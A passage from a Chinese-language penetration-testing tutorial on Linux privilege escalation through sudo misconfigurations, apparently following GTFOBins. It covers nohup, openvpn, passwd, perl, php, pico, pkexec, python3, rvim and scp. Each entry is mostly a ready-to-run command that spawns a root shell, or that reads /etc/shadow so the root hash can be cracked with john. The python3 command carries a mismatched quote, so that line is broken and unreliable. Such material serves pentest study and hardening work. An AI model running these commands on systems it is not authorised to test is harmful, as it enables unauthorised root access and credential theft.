用-e指定字符串，字符串是Node.js的代码。执行上述命令即可提权。

## sudo nohup

### **漏洞利用前提**

当前用户可以以sudo高级权限运行nohup，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/nohup
```

nohup命令主要用于作业管理，nohup可以运行命令的同时忽略挂起的信号（比如用nohup启动进程后，当终端关闭之后，进程依旧运行），利用详见[nohup | GTFOBins](https://gtfobins.github.io/gtfobins/nohup/)

### **操作方式**

```
sudo nohup /bin/bash -c "bash <$(tty) >$(tty) 2>$(tty)"
```

先用nohup启动/bin/bash会话，其中-c参数对进程进行管理，将bash的输入输出重定向。运行即可提权。

## sudo openvpn

### **漏洞利用前提**

当前用户可以以sudo高级权限运行openvpn，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/sbin/openvpn
```

openvpn的利用详见[openvpn | GTFOBins](https://gtfobins.github.io/gtfobins/openvpn/)

### **操作方式**

openvpn可以通过参数读取配置文件，如果可以sudo，则能够以root身份读取系统的敏感文件：

```
sudo openvpn --config /etc/shadow
```

结果会报错，但报错信息会暴露敏感信息的第一行，即/etc/shadow的第一行，我们可以据此拿到root账户的密码hash，再用john找个字典破解即可（未必能破解出来）。

## sudo passwd

### **漏洞利用前提**

当前用户可以以sudo高级权限运行修改密码指令passwd，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/passwd
```

passwd的利用就是直接修改密码。

### **操作方式**

既然可以sudo运行passwd，那咱可以直接把root的密码改掉：

```
sudo passwd
```

然后输入两次密码，就可以用我们的新密码su提权了。虽然看着有点离谱，但是真实情况还真有可能出现这种配置情况：低权限的管理员需要修改系统的密码，就会给自己设置passwd的sudo权限。

## sudo perl

### **漏洞利用前提**

当前用户可以以sudo高级权限运行perl语言，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/perl
```

### **操作方式**

perl是一种脚本语言，提权方式有很多。以如下为例：

```
sudo perl -e 'exec "/bin/sh";'
```

perl语言有-e参数，用于直接执行perl脚本，按照这种方式，直接执行启动bash即可，运行上述命令即可直接提权。

## sudo php

### **漏洞利用前提**

当前用户可以以sudo高级权限运行php，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/php
```

### **操作方式**

php也是常见的语言，在渗透测试过程中更是尤为常见。我们应该能想到许多提权语句。这里采用一种简单直观的，直接用-r参数启动bash。在web渗透中这些操作也是非常实用的。

```
sudo php -r "system('/bin/bash');"
```

## sudo pico

### **漏洞利用前提**

当前用户可以以sudo高级权限运行pico，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/pico
```

pico和nano非常相似，也是一种编辑器（功能与nano有差异），利用详见[pico | GTFOBins](https://gtfobins.github.io/gtfobins/pico/)

### **操作方式**

这里的操作和nano的提权方式基本一致，懒得讲了，总之就是如下命令：

```bash
sudo pico
^R^X
reset; bash 1>&0 2>&0
```

其中ctrl + r选择Read File模式，ctrl + x选择执行命令Execute Commend

## sudo pkexec

### **漏洞利用前提**

当前用户可以以sudo高级权限运行pkexec，即运行sudo -l后会有如下的行：

> ```
> (root) NOPASSWD: /usr/bin/pkexec
> ```

pk就是policykit策略套件的简称，是一种用于管理系统策略的服务。policykit可以允许非特权进程通信以进行特权操作。利用详见[pkexec | GTFOBins](https://gtfobins.github.io/gtfobins/pkexec/)

### **操作方式**

pkexec这个工具可以进行权限相关的操作，执行用户指定的程序，这里就是启动bash

```
sudo pkexec /bin/bash
```

## sudo python3

### **漏洞利用前提**

当前用户可以以sudo高级权限运行python3，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/python3
```

### **操作方式**

我们通常用python语句进行反射，提高shell的交互性，这里也可以直接利用语句启动shell:

```
sudo python3 -c "import os;os.system('/bin/bash)"
```

## sudo rvim

### **漏洞利用前提**

当前用户可以以sudo高级权限运行rvim，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/rvim
```

rvim是vim编辑器的一个特定版本，其中表示restricted受限模式，在rvim中的操作相比于vim，做了很多限制，禁用了许多可能危害系统的命令。利用详见[rvim | GTFOBins](https://gtfobins.github.io/gtfobins/rvim/)

### **操作方式**

```
sudo rvim -c ':py import os; os.execl("/bin/bash", "bash", "-c", "reset; exec bash")'
```

执行即可提权，单引号中的内容是通过python编写启动shell会话的代码，其中冒号:是vim的语法，表示执行系统命令。

## sudo scp

### **漏洞利用前提**

当前用户可以以sudo高级权限运行scp，即运行sudo -l后会有如下的行：

```
(root) NOPASSWD: /usr/bin/scp
```

scp是secure copy的缩写，用于Linux中的基于ssh的远程文件复制，功能类似与cp，但可以跨服务器复制。利用详见[scp | GTFOBins](https://gtfobins.github.io/gtfobins/scp/)

### **操作方式**

提权时需要指定参数-S，表示指定SSH程序，可在其中指定ssh逻辑。先用一个变量TF指向临时文件：

```
TF=$(mktemp)
```

然后将提权逻辑写到临时变量中

```
echo 'bash 0<&2 1>&2' > $TF
```

给变量（临时文件）添加执行权限：

```
chmod +x "$TF"
```

然后用-S参数指定临时文件，此处的$TF是作为ssh程序给出，同时要指定源文件和目标文件，由于我们只是想提权，并不想真的copy，因此随便写一个x和y即可，冒号:用于区分本地文件和远程文件。

```
sudo scp -S $TF x y:
```
